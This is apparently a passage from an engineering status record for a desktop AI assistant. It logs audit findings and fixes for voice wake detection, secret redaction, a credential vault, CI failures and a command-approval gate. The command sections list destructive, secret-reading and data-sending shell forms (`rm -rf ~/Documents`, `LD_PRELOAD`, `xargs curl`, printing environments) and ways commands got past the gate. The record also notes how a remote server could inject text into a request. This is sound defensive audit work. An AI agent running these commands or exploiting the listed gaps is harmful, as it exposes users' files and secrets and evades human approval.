the full text; -x9-6 was closed by the modes' beb16d9, which starts the eval in Interactive), and first run's Agree has
only the time delay against a held key.

Voice: voice-listening-r9-10 (P2: “Okay?” by the voice's rise is taken; reading the rise needs recorded people first,
and may then only make Ember ask again); V2-S6 where nothing can tell (macOS, Linux without parec: after the user's “Hey
Ember” and a pause a video's “Okay.” is taken) and a video's “Ember, allow” on Windows and macOS, both under the owner's
“anyone heard”; Listen once marks nothing; a wake the stream's spotter missed (about 2 in 96 of a video's “Ember, …”
from idle) still opens its window, where only a yes it carries is read against the stream: a request it carries goes to
Copilot as before, on Linux with parec as the user's own words, and a conversation opens after it; V2-F1's owner
decision (a short nameless yes refused as too short without locking the question), not built; V2-F7's “Okay, Ember.”
(P3: answers nothing, as on main); voice-product-x9-3 (the owner's: whether a short correction said while a question
waits is a request; today it gets one unclear note and isn't sent); others' “go ahead” after the user's bare “Hey Ember”
in a busy room sent as a by-name yes (P2, as on main); V2-F13, partly; tasks-approvals-r9-10 (P3); voice-safety-x9-1's
and -x9-3's residues, which need a real Windows loopback, and -x9-2's (an 80 Hz square wave whose 1 to 8 kHz harmonics
the room is taken not to hear, which no speaker does, is still taken 9 of 48 times: recorded, not built; the thresholds
were tuned on synthesised voices and scripted rooms, not recorded people); on Windows a nameless yes in the 2.5 s after
a read-out in the system's voice is dropped, since the output watch knows Ember is speaking only from its own player (as
on main; it fails closed); whether V2-F6's second-voice tests pass on the Windows and macOS addon was not verified here
(P3; CI runs them); voice-roomtalk-x9-2 (P2, the owner's: “Number, can you pass the salt?”, “Amber, open the window
please.” are a wake's request from idle when the spotter fires, each a spelling real wakes come out as), -y9-1's
remainder (“Hey, I'm home.”, “Hey Emma, …” where the first check wrote “Hey Ember”), a two-word false alarm from idle,
“Hey Amber, allow.” in the answer window and “K-embler” (P3 each).

Product: safety-privacy-r9-6 (P3); other languages' download-warning wording; what else counts as a protection turned
off (“Turn off BitLocker”, “Add exclusion”, “Do not show this warning again”); GNOME Secrets and the browsers' own
password pages on the never-look list; `*_key=` over-redacted in logs; which button each toolkit makes a warning's
default (product-safety-y9-1's residue); product-ui-y9-1, -y9-2 (P3); tasks-approvals-r9-7, -r9-8; home-r9-2, -r9-4,
-r9-5; first-run-r9-3 to -r9-7, -r9-9, -r9-10, -r9-12, -r9-13; accessibility-r9-3, -r9-4, -r9-7, -r9-8;
voice-speaking-r9-4, -r9-5, -r9-7 to -r9-10 and the rest of -r9-6; short Italian and Portuguese messages still read in
Ember's English voice (product-platform-x9-1's rest) and “Read it out” over silence on a run's first try at speech
(-y9-2); reliability-r9-6 to -r9-9 and -r8-2; install-docs-r9-4, -r9-10; product-platform-flaky-3-F1 (P3, macOS: an
accessibility key changes when a hash collision comes or goes, so a field remembered secret only by its earlier key may
not be recognised; one secret by role or label still is); and the recommendation to run `ssh-macos` on pull requests
that touch commands. install-docs-r9-2, -r9-6 and -r9-8 are this record's own (CHANGELOG.md and STATUS.md).

Command classes and runners: commands-classes-y9-4's rest (P2: a command handed to a new terminal window or a detached
session, `xterm -e`, `gnome-terminal --`, `konsole -e`, `tmux new -d '…'` and `screen -dm`, asks as on main without the
inner command being read, so what is refused alone can be allowed there by a yes); -y9-6's rest (P2: PowerShell's `+`
joining a read into an address, a variable in a non-fetcher's address and xargs with no replace string handing words to
a sender run as on main); -y9-11 (P3: `python3 -m pydoc os`, `./build.sh release`, `npm run test:delete` and `python3 -m
ipykernel install --user` ask where main ran, and `cat my-passwords.txt` runs); `python3 -m unittest evil` and `python3
-m pydoc evil` of a downloaded module named without its path are not seen as naming the download (P2, as on main);
“trash the build folder” as the whole request announces `rm -rf build` (the commands merge's integ-y-6, P3, as on main).
From the fix's and the repair's own lists: `az keyvault secret show -o tsv --query value` prints the bare value (the
command itself asks), `git -C <a downloaded folder> status` and `chmod +x` of a download run as on main, a runner that
hands words to the project's own program (`go run x.go 'npm publish'`, `cargo run -- …`, `java -jar tool.jar '…'`,
`dotnet run -- …`, `npm test -- --exec '…'`) is not read, `$(… | sed s/:/-/g)` asks, a program named `constructor` or
`toString` ends unreadable (fails closed), the SQL files of -r9-4, `python3 -m myapp`, -r9-6's fetch routes, one-purpose
senders (they ask as unknown programs), -r9-11's files, and the owner's -r9-10 (three phrasings of a deletion held
back); commands-remote-r9-12 to -r9-16 (P3). The commands merge: integ-y-3 (P3, above), integ-y-4's code (P3: `git -c
remote.<name>.url=<helper>::x` and `git config -f .gitmodules submodule.<name>.url` carry no `unclear.git-ext`, on this
tree and at 681c36a), integ-y-5's rest (P3: a download told to detach when an interpreter, a build tool or a wrapper
runs it is announced in Autopilot), integ-y-7 (P3: when `heldByWords` makes Autopilot ask, the card gives no reason).
New friction (P3): `pm2 save`, `flush`, `env` and `monitor` and any pm2 or forever verb that isn't a listing ask; `tmux
-uL sock ls` and `zellij --max-panes 5 list-sessions` ask; `npm run build -- --clean` asks; `git clone
"https://github.com/$(git config user.name)/x"` asks. Commands-runners: commands-runners-y9-3 (P3: eight commit bodies
have a line of 91 columns); `npx`, `pnpm exec`, `yarn exec` or `npm exec -- cross-env LD_PRELOAD=… jest` asks but
without `unknown.program` (P3); `./node_modules/.bin/frobnicate LD_PRELOAD=/tmp/x.so` (a bin with no row, by its path,
handed an assignment) runs as on every baseline (P3); a project's publishing tool with no row run by a manager (`yarn
np`, `yarn gh-pages -d dist`, `yarn surge dist`, `yarn prisma db push`) runs, as on every baseline (the owner's
trade-off: asking would stop a project's own tools running by name); `[powershell] yarn frobnicate
$env:APPDATA\ember\settings.json` runs; `yarn frobnicate 'rm -rf ~/Documents'` is announced in Autopilot as `./tool '…'`
is; `frobnicate SHELL=x.sh` and `x=.npmrc` announce with “use frobnicate”; and friction that asks: `npm test --prefix r`
(npm's `--prefix` value is the name of the R program), `yarn next start`, `pnpm tsx watch src/index.ts`, `yarn nx serve
app`, a word Ember can't see handed to a script (`npm test "$EXTRA"`, `yarn test $FILE`), a program with a row as a
script's name or argument (`yarn test docker`, `yarn open`), and the publishing tools (`yarn vercel deploy --prod`,
`yarn lerna publish`).

The vault: the vault merge's integ-z-3 (P3: a fragment of a value at the cut of a run over 4 MiB where its printed form
doesn't fit the 8,192 characters looked at each side, or where it is split inside a DCS, APC or OSC string; it takes an
escape string of about 8 KB inside a value, such as an OSC 8 link, or a value over about 400 characters with a colour
code on every character), integ-y-4 (P3: an unanswered Secure Form never runs out of time; it needs the Confirmer's
limit made reachable and a rule for a form someone is still typing in, and meanwhile the wait counts as waiting on the
user and Stop ends it), integ-x-5 and the final merge's integ-x-3 (P3: the policy proof's corpus has no `vault_fill`
step; a new family of the shared harness, covered meanwhile by `vault-fill-policy.test.ts`), and their residues: a value
that an unfinished escape stands before and a colour code also splits loses all but its first character (integ-z-1); the
cost of `clearCut` with a password of 1,024 characters on the cut is 170 to 240 ms a side, and a value whose printed
form reaches more than 63 characters from the cut loses that side of the output (integ-z-4); after a closed form only
the field the fill named is kept as refused, a paste shortcut is judged as before (integ-x-2); a start failure's stderr
is kept to its first 8 KiB before anything reads it, and a remote's refusal reason is cut raw in flow.ts (integ-x-1,
integ-y-1); an Enter the Secure Form holds back is silent (integ-y-3); a Cancel after a refused Save is nobody's no
(integ-z-2). From the lane: forms the redactor doesn't find (base64, a reversed or full-width value, a reordered address
or a `<br>` between its lines, a name's parts apart, named entities beyond the five markup ones, “MMYY” with nothing
between, a card with four spaces between groups, an upper-cased password: vault-3-x9-5, P3); a short value that isn't a
secret part (an expiry, a two-letter name) is still marked where it stands alone, so a page listing every MM/YY shows
which is the expiry (P3, the owner's); an extension call already running when a fill happens can still fail with the
value in its text (vault-3-x9-4, P3); the audit log's `value` of a refused action is cut at 120 characters before the
audit's redactor sees it (P3: a value across the cut leaves its first part in the file, 0600, never sent); no test pins
main's quote maxima below the helpers' caps (vault-3-y9-1's rest, P3); a field a site prefilled with a vault value
becomes secret and the task can't type in it (P3); not built, by the slice's own list: adding or editing an entry from
Home, filling over SSH or in WSL and filling on Ember's desk. Not run here: the real-window leak journey (no pyatspi;
CI's `el8` job runs it), the Windows bridge's `fillValue` (never compiled here), macOS and a real keyring.

The final merge: integ-y-2's remainder (P2; fixed after the round's push by the stop-yield package, under “After the
round's push”, with one pass's hold left: what follows is the measurement and the design it was built from): the main
thread was held at the end of a command run that kept 4 MiB, measured on eaab87f at 959 ms with no vault entry, 1,258 ms
with a login, a card and contact details and 1,591 ms with three of each (the resolver's figures 966, 1,286 and 1,716),
against Stop's 300 ms. Where it goes (the resolver's stages, 4 MiB of coloured lines): decode 3 to 6 ms, stripping the
terminal codes 33 to 48, the vault's redactor 116 on the first pass (the text as printed) and 78 on the second (the
clean text) with one entry, `redactSecrets` 392 to 456 (60 passes, the longest, the MySQL client's pattern, 152), the
check's own copy of the text 441 to 449 before the fix. It can't be cut into slices of whole lines with the same bytes,
because several passes match across lines with no bound (`PRIVATE_KEY`'s `[\s\S]*?`, the string and OSC escapes, the
vault's white space and invisible characters between words, Key Vault's 4,000-item run, the list-argument patterns). The
design that keeps the bytes identical by construction: (1) yield an event-loop turn between whole-text passes, not
slices (commands/redact.ts exposes its 60 passes as a list that `redactSecrets` folds and an async variant awaits
between; the vault's redactor does the same per pattern; `cleanOutput` becomes async, checks the flow's Stop at each
yield and returns nothing for the model when stopped), so the longest hold is the longest single pass, 152 ms here,
which adversarial output can make longer (integ-x-4's run), so that pattern needs its own bound first; (2) cheaper by
the same bytes (the colour codes make the whole text two-byte, which doubles the vault's passes: a Latin-1 round trip
halves them, and a prefilter skips values not present); (3) a regression test that the stop shortcut's handler gets an
event-loop turn within 300 ms while 4 MiB with vault values is cleaned, which can only fail until (1) is built.
integ-x-4 (P3, open again): a run of Azure Key Vault secret ids reads slowly (1.4 MB in about 0.7 s, as before the
round's vault), for a stop that provably hides no less (round ten's r10-commands bounds that pass for output that holds
no `"value"`; ids with a `"value"` among them still take about 1.6 to 2.0 s). final-z-1 (P3): a Key Vault value in a
flat id-first object isn't hidden when an earlier id with no value comes before it and a stray `"value"` after (as at
every tree before; real `az` JSON closes each object with `}`, which ends the run); the reverted fix caught some of
these. final-z-2 (P3): Apps & privacy's new sentence, “Your organisation has turned off filling in logins, cards and
contact details from its vault.”, reads as the organisation's vault: it wants “Ember's vault”, and its pinned string
changed with it. Voice: voice-answer-take's rate for a real voice isn't measured (3 of 120 is the test voice's), and a
recogniser handed “Okay, go with it.” with 500 ms of the room before it came out empty 16 of 40 times on both backends,
which no path of the engine produces (its takes start 37 to 65 ms before the speech): a note for the day a take's
pre-roll is lengthened.

Commands: commands-held-y9-2's rest (P3: 418 lines of the form `cd X ; cd -- X && …` run where 4d64d3a, misreading `--`,
asked), -y9-3's rest (P3), -x9-8 (P3: nested held lines take about twice as long) and -x9-7 (the owner's);
commands-closed-y9-2 (P2: a path program counts as the project's own in whatever folder the model's `cwd` chose, as on
main), -y9-3's rest and -y9-7's rest (P3: `hugo`, `latexmk`, `exiftool`, `sox` still ask), -2 (P3: `pwsh run.ps1` asks),
-4 (P3: `bat --pager 'sh x.sh'` runs; commands-classes closed the rest of its family and commands-closed-1), `dart pub
cache clean` (P3), and the comparison's guard. Memory: memory-r9-11 (P3) and -y9-1 (P3: passphrase-style secrets said
with a verb or as a phrase are still kept); secrets still kept (a recovery phrase with no name the guard knows, a
password's hint, licence keys, passport, tax, health and plain account numbers, a date of birth) and ordinary facts
still refused (“The Wi-Fi is HomeNet5G”, a gate number); a forgotten fact reworded with no word in common can come back
from a task's result, or from the model saving it with remember against the note; Forget everything still leaves the Ask
box's own history of 20 requests, as on main; under the managed line `#memory-hint` still shows, and with memory off by
policy and nobody signed in the owner line still says “Sign in with GitHub to use saved memory” (memory-r9-3's rest); an
installed app's first word still silences a person of that name (memory-x9-9's rest: “Grace Hopper Simulator” and
Grace); names asked about are remembered only until Ember restarts; and the owner's: listing more than six facts when
asked, Undo of a Forget while the organisation has memory off, keeping declined names across restarts. Models and
extensions: integrations-x9-1's residue (P2, the owner's design: a remote server's notice a few milliseconds before a
request is built can put new text in that one request, at most twice a conversation; closed in round ten for remote
servers, which now run through Ember's launcher and pass no notice on); -y9-1a (P3: Home has no word for a server held
out for the rest of a conversation), -y9-2 (P3: workspace libraries orphaned under a replaced key stay unlisted);
-r9-1's rest (a server that lists otherwise to Ember's own probe than to the session shows the probe's list on Review
tools; the extra list after each call), -r9-3's (unlisted libraries of a service the user moved away from) and -r9-4's
(copied files after a removal that couldn't be saved); -r9-6's quoted JSON arguments and -r9-13, partly; -r9-7, -r9-8,
-r9-10, -r9-11, -r9-12 (P3); a key with a hidden character saved by an earlier build counts as no key while Home's row
says one is saved; and the owner's: whether Projects takes data and settings files (`.csv`, `.xml`, `.ini`, `.conf`),
refused meanwhile. Earlier rounds' Left stands except where this round's fixes are named above.

**After the round's push** (13 to 14 November; times are UTC, from the commits). The branch was pushed at 16f5ee2 and CI
ran on it and on every push after it. What it found, and what was done about it before round ten's fixes, in the order
it happened. CI by head: at 16f5ee2 the `el8` job failed (the vault's page address), the Windows job failed (the Ask
box) and the checks job was cancelled at its own 25-minute limit; at 54c119f `el8` failed again (Chromium refuses the
helper's fill) and every sandboxed renderer died at start on the Windows runner; at bcce6a4 `el8` failed twice over (a
GTK role and a history save) and the checks job was cancelled; at d41898c `el8` and macOS passed, Windows failed on the
Ask box again and the checks job was cancelled; at bc47669 the macOS job's `npm test` failed on two tests that were at
fault; at 32178e6 every job passed, and so at bcbd4f1 and addfc65; at 079e73d every job passed but the voice end-to-end
test. At ea4bc03 the run was cancelled by the next push, and at 688f6c1 every job passed; the heads after it are in the
tenth round's entry (“CI after the round”).

**The vault's page address on Chromium** (9f13339). The `el8` job's real-window canary test failed at 16f5ee2: the
helper found an Electron sign-in page's document but read '' as its address. It read only the Document interface's
“DocURL”, which is Firefox's name; Chromium's ATK document answers “DocType”, “MimeType”, “Title” and “URI” and no
other, and at-spi2-atk 2.26 turns its null for any other name into ''. So every Chromium page reported no address, and
the vault, which binds an entry to a site by its address, had none to compare. The helper now reads “DocURL” and “URI”
(a document that gives two different addresses, or fails to answer, still reports none; its title is never read), with
two sidecar self-tests that fail without the change (`npm run test:sidecar`: 150). The next run, at 54c119f, failed the
same test somewhere new: the helper's fill of a field on a Chromium page is refused with `background_unavailable`,
because Chromium's ATK implements no `EditableText` (docs/RESEARCH.md says so; the product is right, and the worker
types the keys). The test now asserts for the Electron page its address, the exact refusal and that nothing was written,
and takes the helper's own fill and every leak check to a GTK sign-in window (ed36fec). The third run, at bcce6a4,
failed that GTK test because GTK 3 reports a one-line field as “text” where Chromium says “entry”; run locally for the
first time on an Xvfb with AT-SPI (Python 3.12 and at-spi2-core 2.52, not EL8's), the test with the role fixed then
found a real leak: “Hello ada.canary-user@example.org” in full in the screenshot, 213 green pixels. The helper withholds
a label that repeats what a secret field holds, and a filled field is secret, so the label reached Perception with no
words, nothing recognised it, and only secret elements are blacked out. Once anything has been filled in the run, what
the helper or Perception withheld for that reason is blacked out as a secret field is (e2cbbf0, merged in d41898c; under
5 green pixels). `el8` passed at d41898c, and the seventeen desktop files now run locally too (86 passed, 1 skipped at
e2cbbf0). Not covered: a vault fill typed on a Chromium page under the borrowed keyboard has no real-window leak test,
and a page that repeats a value the user typed into a secret field themselves (not from the vault) is not blacked out by
this rule.

**Stop at a run's end** (the stop-yield package, one lane; 49b53db, 427efa5, bee44c2 and 97146b4, merged in 87231e0; it
answers the final merge's integ-y-2, P2, below). At a run's end `finishRun` made the cut between the first and last
output, cleaned up to 4 MiB and redacted its own check copy in one go on the main thread. Measured on 16f5ee2's code
through `runCommandTool` with a watcher that counts event-loop turns, on 4 MiB of coloured build output: no turn at all
during the clean, and a Stop pressed there was seen only after the output had been shaped for the model; the longest
hold was 1,163 to 1,306 ms with one of each vault entry and 1,698 to 1,901 ms with three (966 ms with none, measured at
eaab87f). Now the cleaning is a list of steps, one whole-text operation to a step, with a Stop check before each and a
macrotask between them once 8 ms of steps have run (`REDACT_PASSES`, `redactSteps`, `runStepsYielding`, the vault's
`textSteps`, `cleanOutputAsync`, an async `finishRun`). Between steps the text lives only in generators' locals, so
nothing un-redacted reaches state, the audit log or the task, and a Stop drops it and hands the model nothing (“Stopped.
Do nothing more.”; the end is audited with numbers only and `stopped: true`). The bytes are the same by construction,
and were checked against 16f5ee2's own code: old and new `cleanOutput` over 124,038 cases (every corpus command, the
string literals of the redaction and output tests, 35 wrappings of a filled value, with no, one and three vault entries)
0 differ, `stripTerminal` over 6,895 (four 4 MiB shapes) 0, `cleanOutputAsync` over 2,967 0, `clearCut` over 288 cuts 0.
Longest hold afterwards, the same input: 132 to 188 ms with no vault entry, 134 to 175 with one and 138 to 172 with
three at the first fix, and, after the first review, 115 to 216 ms on output coloured on every character, so the margin
to Stop's 300 ms is about 84 ms at the worst run seen. The reviews: x9-1 (P2: colour on every character made single
steps of 161 to 359 ms; each whole-text operation became a step of its own, bee44c2), x9-2 (P3: the docs said “at least
every 8 ms”; corrected), y9-1 (P2: taking the user's typed lines out of the check copy held 870 ms with a thousand of
them; a step per line, 97146b4, 135 to 190 ms, and a Stop 650 and 800 ms in is answered within 1 ms where it had been
about 840 ms late) and y9-2 (P3: the instructions check over 4 MiB is one step of 190 to 230 ms; the docs name it). Six
of the new tests failed on 16f5ee2's code first; none asserts a time. Gate: `npm test` 521 files, 16,869 passed, 20
skipped; the kill-switch deadline 2 of 2; the commands comparison 289,439 cases, 0 failures, 0 weaker asks, 0 unproven
against 4d64d3a and main (4,121 looser than 4d64d3a, all of the allowed kinds), exiting 1 only on the known plausibility
guard. What it left: stop-yield-x9-left-1 (P2: 4 MiB of Azure Key Vault secret ids with no value still held one pass for
about 1.6 s; round ten's r10-commands bounds it for output that holds no `"value"`, below), y9-2 and x9-left-2 (P3:
single regex steps of 140 to 200 ms on colour-dense output and the MySQL client's `-p` pattern) and x9-left-3 (P3: no
unit pin that `clearCut` equals a frozen copy of the old one; only the scratch differential compares them). The design's
second step, a one-byte text for the vault's passes, was not built: the vault's steps are 20 ms at worst.

**The answer kept at quit** (0e29efa). The `el8` job failed conversation-history-live once, at bcce6a4: after a normal
quit the saved conversation held the question and not the answer Home had shown. Home shows each word as it streams, but
the host wrote the answer's line only when the answer's own message reached the presenter, so quitting in that gap
cleared the stream and stopped the runtime, and “Keep my recent conversation” lost what the person had read. A host unit
test and a scratch probe (a model that streams the answer at once and holds its finish 20 s; quit as soon as Home shows
it) both reproduced the file exactly. Now quitting keeps the words Home showed as one line, marked stopped short as Stop
keeps one; if the answer's message still arrives while Ember quits with the same words, the line is marked whole; words
Home never showed are not saved, no second line is added, and the switch, the owner check, Forget everything's fence and
the store's stripping of per-run ids apply as to any line (the probe, quitting 107 ms after the words showed: both lines
saved; before, only the question). Left then, and fixed in round ten's r10-memory: ending the desktop session (log-off,
shutdown, the display gone) neither stopped the agent nor flushed the history.

**The two time limits.** The `el8` job's, 25 to 40 minutes at c3eefc7, is in the paragraph above. The checks job's
followed from its own measurement (install-docs-r10-1, which round ten's re-rate found at 16f5ee2 and the integrator
took at once): it was cancelled at 25 minutes at 16f5ee2 (the renderer journeys cut off at 7 min 40 s) and at d41898c
(the integration step took 16 min 24 s and the job ran out 2 min 43 s into the journeys), with every finished step
passing. Over the runs measured the integration step took 6 min 23 s to 16 min 24 s, the renderer journeys 6 min 59 s to
7 min 20 s where they finished, and everything before about 6 min, so the slowest run needs about 30 minutes; successful
runs took 21 min 40 s (32178e6) and 23 min 47 s (0fa8bf0). Its limit is now 40 minutes (bc47669), with no test dropped
or shortened; a unit test pins it against that measurement, and splitting the integration step is the follow-up if it
nears 40.

**Test faults.** 5d94c65: the macOS job's `npm test` failed at bc47669 on two tests that had passed on every other job
and run. The vault's Home list test looked for the user name “ada” in a list that carries each entry's random
hexadecimal id, and one id spelled it (its user name is now one no id can spell); the sidecar's keep-connected test read
the fake helper's status file between its creation and its first line and took the empty read for a helper with pid 0
(it now counts whole lines). 54944b8: a Home journey (“without the browser's scroll anchoring”) measured a drift of
1.554 px. Ember held its place exactly (every correction it made was a whole number, and the held Copy came back to the
pixel); the pane's 420 ms rise (a 6 px translate) was still playing when the test measured, 145 ms in, which reproduces
1.54 px on demand, so the fixture now finishes the entrance transitions first and no tolerance changed (follow-up P3:
`keepingComposer` doesn't carry a sub-pixel residue between renders). 100ead6: the voice end-to-end test “FAIL match” at
079e73d was the early wake check rejecting the other voice's wake once; offline it was one rendition of the test voice,
cut mid-word at one placement, written “Amber turner” (3 of 600 renditions and placements; the voice is rendered anew
each run). The product is unchanged, since accepting it would widen what counts as a wake (“Amber” is someone's name by
design); the test now writes four renditions and uses the first that Ember's own engine hears properly at 16 frame
placements, and the application's run must still hear it by voice. Passed on every push since.

**The Windows Ask box.** The Windows job's hit test failed at 16f5ee2: for 22 s the window under the pointer was never
the Ask field but the runner's console, because the Ask box had closed (cifix-2 had seen the same once, unnamed). Each
run after that ruled something out, in this order. 16f5ee2: nothing recorded the foreground or the box's own events; the
box closes only on a blur after its 1.5 s handover (`OPENING_MS`), so a blur was the only fit, but who took the keyboard
was not in the evidence, and nothing in 237fd04..16f5ee2 touched the path (7a47616 made the test record the foreground
every 20 ms and every show, hide, focus and blur of Ember's windows, and fail at once if the box had closed). 54c119f:
not this failure; every sandboxed renderer died at start on a runner in another region (`renderer_gone`, exit code
-2147483645, also a plain Electron window on a `data:` page), so nothing in the code. d41898c: the timeline named it:
the box showed at 19 ms, took the keyboard at 83, and at 1,527 ms the test's own app, the bench typed into before the
chord, became the foreground; the box blurred and hid at 1,538, about 10 ms after its handover had ended, so it closed
as designed (97274ed timed the test's own steps on the same clock). bc47669 (passed): the same return at 1,490 ms, taken
back at 1,503 by the handover; the intermittency was only whether it landed inside the 1.5 s. d22a353 spaced the test's
read to 3 s and its pointer move to 6 s: at 32178e6 the bench still took the foreground at 1,396 ms with the test idle,
so not the test. bcbd4f1 (a list of every top-level window that comes or goes): none did; the return came at about 900
ms there, so not a fixed delay. b474faa (Windows' own foreground and focus events through `SetWinEventHook`): the
foreground went from the box straight to the bench with the Win and Alt keys up and no shell window in between, so not
the shell's handling of the chord. f20ad65: the return came while Ember's read of the bench was in flight, 49 ms before
its answer; 39dfdbc: the bench raised nothing of its own first, and its source has no code that focuses or activates;
Ember's read answered 35 ms after the return. 2d7b0b4 (`EMBER_TEST_ASK_READ`, a development switch): with the read
delayed to 4 s the bench took the foreground 780 ms into the read and the box closed; with the read off it never did.
079e73d left one stage of the read out at a time: with no host read, no tree walk or no text and selection reads the
bench never took the foreground, and with only the looks around secret fields left out it did, 745 ms into the read and
28 ms before the answer; so the stage is the text reads. addfc65 timed each step of a text read: the bench took the
foreground in the first read (its Name field), in the “caret” step, 2 to 8 ms after the step began. The cause: UI
Automation's text-pattern caret arithmetic (`Clone`, `MoveEndpointByRange`, `GetText`, `CompareEndpoints`) on a plain
native single-line text box with a bare caret hands the app being read the foreground. The bridge's `EM_GETSEL` found no
selection there, so the read fell through to it. ea4bc03: such a box's caret and selection now come from the control
itself (`EM_GETSEL` and its value), a box that still falls through to the text pattern gets no caret arithmetic (its
caret is left unread), password fields stay out of it, the secret check still comes first, what is read is the same, and
the Windows test now fails if the box loses the keyboard even once while it is up, the read running meanwhile (the 1.5 s
handover stays in the product). Why the arithmetic does it was not established: the bridge is a managed UI Automation
client, so a Win32 edit without a provider of its own is served by client-side proxies in the bridge's process that talk
to the control by window messages, which fits but is not shown. Seen on Windows Server 2022, elevated, on CI only; on a
real desktop the box could have closed by itself about a second after it opened when the return landed past the
handover. 688f6c1 added a probe that opens the box over the bench, Notepad and WordPad. CI's run of it (every job
passed) confirmed ea4bc03: the box never lost the keyboard in the main test, and the bench never took the foreground in
the probe; but Notepad's multi-line edit took it 958 to 962 ms after the box showed, before Ember's read answered at 998
ms, and WordPad's rich edit never did in a 2.8 s read. 13292a3 reads a multi-line native edit's caret and selection from
the control too (the same 64 K limit, password fields left out, the same fail-closed rule) and leaves rich edits as they
were; at 13292a3 the Windows job passed and the probe's Notepad opening kept the box open to the end. Still open: a
Chromium page, a WPF window and Word answer through their own text providers and still reach the same arithmetic;
whether they hand their app the foreground is unmeasured and needs an opening over each. A rule that takes the
foreground back after the handover was written down with its hazards (an Alt+Tab to the app must not be fought, nor a
user typing into the box) and not built, since the cause is in the read.

### Product audit fixes, tenth round (2026-11-13 to 2026-11-14)

After round nine's push each area was rated again at 16f5ee2 (a read-only checkout, built; main at 01493d0 beside it).
This time all thirteen areas have both a re-rater's score and a challenger's, the companion and Ask and the eleven
challengers that round nine could not reach among them. Scores (re-rater / challenger): commands, WSL and SSH 7.3 / 6.8;
models, providers, extensions and projects 7.6 / 7.0; memory 8.2 / 7.9; companion and Ask 8.2 / 8.6; install, docs and
developer experience 8.3 / 8.4; listening 8.5 / 8.7; speaking 8.5 / 8.5; tasks and approvals 8.6 / 8.6; first run and
setup 8.7 / 8.6; Home 8.7 / 7.8; safety and privacy 8.7 / 7.8; reliability and platform 8.8 / 8.7; accessibility and
copy 9.2 / 9.1. Only accessibility reached 9 from both. The re-raters listed 5 new P1s, all in commands, and 24 new P2s
(commands 4, companion 5, install 3, memory 3, speaking 2, and one each in first run, Home, models and extensions,
reliability, safety, tasks and listening), besides what round nine left open. The challengers moved it: they added P1s
(commands-remote-c10-1, -c10-2, home-c10-1, safety-privacy-c10-1) and raised commands-remote-r10-6, safety-privacy-r10-1
and integrations-c9-4 to P1, so 12 P1s were open (commands 8, safety 2, Home 1, models and extensions 1); they added
five P2s (commands-remote-c10-3, home-c10-2, home-c10-3, memory-c10-1, safety-privacy-c10-2), raised integrations-r10-2
to P2, and lowered companion-r10-2, -r10-3 and -r10-5, install-docs-r10-3 and voice-listening-r9-10 to P3. The P1s:
commands' eight (`python3 -Em twine upload` and `make -kCr` getting past round nine's fixes through bundled short
options; a file's contents leaving through `xargs curl` or a PowerShell expression; a SQL file a client runs; downloads
by `s3cmd`, `yt-dlp` and the like marking nothing; commands that print an environment or a secret and run unasked, their
output reaching the model unredacted; Autopilot announcing a cloud command that prints secrets; a remote's gate 2
running what Assisted's check cleared where that computer's administrator had turned the check off), safety's two (a
task rewriting settings.json through an editor whose title names no folder; a hand edit of settings.json turning on a
model provider at any address with a forged card), Home's one (in Autopilot a root computer's Commands row said every
command asks, and locked the switch that would make them ask) and integrations' one (a remote plugin server's redirect
carrying the plugin's key and a call's arguments to another host).

The round's seven packages ran in four lanes, each in its own worktree off d8a3068 (round nine's branch with the
answer-at-quit merge), one after another within a lane: r10-commands (lane r10cmd); r10-safety, then r10-memory
(r10safe); r10-modes-copy, then r10-voice (r10ui); r10-integrations, then r10-install (r10integ). Each package ran as in
round nine: a fix with a test seen failing first, an adversarial reviewer (-x10-N), a repair, a second reviewer (-y10-N)
and a resolve step told to correct or revert and design nothing new. Lanes never rewrote their commits, so a few fail
the gate alone and pass at the lane's tip (r10-integrations' 23209c1, 5fb8d71 and 9b92e16, which fold into ffeee2b,
b85ba86 and 208df26; r10-memory's 9d6b84c, which fails ui-copy.test.ts until 4a1f7d9 right after it, over a curly
apostrophe's spelling in a regular expression). At d9172da the branch has 137 commits since 16f5ee2, 13 of them merges
(22 on the first-parent line), each with a signature header and the session's trailer and none with a co-author line
(counted on the tree; the machine has no allowed-signers file to verify them against). At af2ec94, the pushed head, it
has 147, 15 of them merges (26 on the first-parent line), the same holding.

**r10-commands** (lane r10cmd; 39 commits to f4d8085). Thirteen findings, each confirmed on the tree first, fixed as a
class: commands-remote-r10-1 and -r10-2 (`python3 -Im twine`, `-OOmtwine`, `make -kCr`: a short option cluster is read
wherever `-m` or a path option sits in it, so round nine's `python -m` and download fixes hold; the comparison then
showed `python3 -Im pip list` asking on main and running here, so pip is judged both ways where they differ); -r10-3 (a
sender fed input Ember can't see: `xargs` or `parallel` running a fetch tool on input from a pipe or a file, and
PowerShell's sender arguments that compute something, are `send.contents`; `Resolve-DnsName` and its like ask as `dig`
does); -r10-4 (SQL files are read like scripts: `psql -f`, a client's `<`, `sqlcmd -i`, `clickhouse-client
--queries-file`, judged as the client would run the text, so a repo's own `psql -f schema.sql` with a `CREATE` asks as
`psql -c` would); -r10-5 (`s3cmd get`, b2, `gdown`, `yt-dlp`, `huggingface-cli`, `npm pack <registry package>` mark
their file as a download, `exec > f` and a variable output name likewise); -r10-6 (`ps` with environment output, `docker
inspect` without a `--format` that leaves `Env` out, `compose config`, `systemctl show -p Environment`, `git show
REV:.env` and `git grep` for a secret-named word over files ask as secret readers; the redactor hides more short names,
a scheme's credential, webhook addresses and `django-insecure` keys); -r10-7 (`python3 -m zipfile -e` and `tarfile -e`
unpack as `unzip` and `tar` do); -r10-9 (a Python or Node program the task wrote or downloaded, and in the repair Deno,
Bun, `tsx`, `go run`, a single-file `java` and pytest's files, asks as code Ember can't read first,
`unclear.script-code`; a `sed -f` or `awk -f` file is read and judged as the program it is, and a patch the task wrote,
applied by `git apply` or `patch`, counts as the task's own writing); commands-remote-c10-1 (cloud commands that print
secrets, `--show-secrets`, `pulumi config get`, `heroku config`, `netlify env:list`, `vercel env pull`, `gcloud secrets
versions access`, `kubectl exec -- env`, are `secret.cloud` and keep Autopilot's question; an unknown cloud verb counts
as a program Ember doesn't know); -c10-2 (a remote's gate 2 obeys that computer's own administrator, Settled 20 below);
-c10-3 (Assisted holds a command the user's own words rule out or hold back in code, Settled 19) and
stop-yield-x9-left-1 (a `"value"` prefilter for the Key Vault patterns: 4 MiB of secret ids with no value takes one pass
of 140 to 180 ms where it took 1,533 to 2,254, byte for byte the same over the 4 MiB and 2,000 random mixes). The
re-rate's -r10-8 (the heading “as you asked”) went to r10-modes-copy. The first review (x10, six findings: one P1, five
